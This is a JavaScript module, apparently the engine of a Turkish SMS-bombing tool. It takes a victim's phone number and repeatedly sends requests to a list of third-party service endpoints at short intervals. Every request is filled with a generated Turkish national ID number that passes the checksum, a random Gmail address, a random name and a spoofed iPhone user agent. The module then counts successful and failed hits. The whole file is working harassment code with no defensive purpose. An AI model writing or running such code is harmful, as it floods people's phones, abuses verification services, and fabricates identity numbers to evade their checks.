'use strict';
const { get, post } = require('../lib/http');

const UA = 'Mozilla/5.0 (iPhone; CPU iPhone OS 15_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148';
const ADLAR = ['Memati', 'Ahmet', 'Mehmet', 'Ayşe', 'Fatma', 'Emre', 'Burak', 'Selin', 'Deniz', 'Kerem'];

function norm(gsm) {
  let n = String(gsm).replace(/\D/g, '');
  if (n.startsWith('90') && n.length > 10) n = n.slice(2);
  if (n.startsWith('0')) n = n.slice(1);
  if (n.length !== 10) throw new Error('Telefon 10 hane olmalı (5XX XXX XX XX).');
  return n;
}

const rnd = (n) => Math.floor(Math.random() * n);
const harf = (n) => Array.from({ length: n }, () => 'abcdefghijklmnopqrstuvwxyz'[rnd(26)]).join('');

function tcUret() {
  const d = [1 + rnd(9)];
  for (let i = 0; i < 8; i++) d.push(rnd(10));
  d.push(((d[0] + d[2] + d[4] + d[6] + d[8]) * 7 - (d[1] + d[3] + d[5] + d[7])) % 10);
  d.push(d.reduce((a, b) => a + b, 0) % 10);
  return d.join('');
}

const baglam = (tel) => ({
  gsm: tel, gsm0: '0' + tel, gsm90: '90' + tel, gsmIntl: '+90' + tel,
  tc: tcUret(), mail: harf(20) + '@gmail.com', ad: ADLAR[rnd(ADLAR.length)]
});

const doldur = (v, c) =>
  typeof v === 'string' ? v.replace(/\{\{(\w+)\}\}/g, (_, k) => c[k] ?? '') : v;

function istekHazirla(uc, c) {
  const cfg = { url: doldur(uc.url, c), headers: { 'User-Agent': UA, ...(uc.headers || {}) } };
  if (uc.params) cfg.params = Object.fromEntries(Object.entries(uc.params).map(([k, v]) => [k, doldur(v, c)]));
  if (uc.json) { cfg.headers['Content-Type'] = 'application/json'; cfg.data = JSON.stringify(doldur(uc.json, c)); }
  if (uc.form) { cfg.headers['Content-Type'] = 'application/x-www-form-urlencoded'; cfg.data = new URLSearchParams(doldur(uc.form, c)).toString(); }
  return cfg;
}

async function tek(uc, c) {
  const cfg = istekHazirla(uc, c);
  const r = uc.method === 'GET' ? await get(cfg.url, cfg) : await post(cfg.url, cfg.data, cfg);
  if (r.status >= 400) throw new Error(`HTTP ${r.status}`);
  return true;
}

async function vur(liste, gsm, adet, aralik = 250) {
  const tel = norm(gsm);
  const c = baglam(tel);
  const isler = [];

  for (let i = 0; i < adet; i++) {
    const uc = liste[i % liste.length];
    isler.push(
      tek(uc, { ...c, tc: tcUret() })
        .then(() => ({ servis: uc.ad, ok: true }))
        .catch((e) => ({ servis: uc.ad, ok: false, hata: e.message }))
    );
    await new Promise((r) => setTimeout(r, aralik));
  }

  const sonuc = await Promise.all(isler);
  return {
    gsm: tel,
    istenen: adet,
    basarili: sonuc.filter((x) => x.ok).length,
    basarisiz: sonuc.filter((x) => !x.ok).length,
    detay: sonuc
  };
}

module.exports = { vur, norm };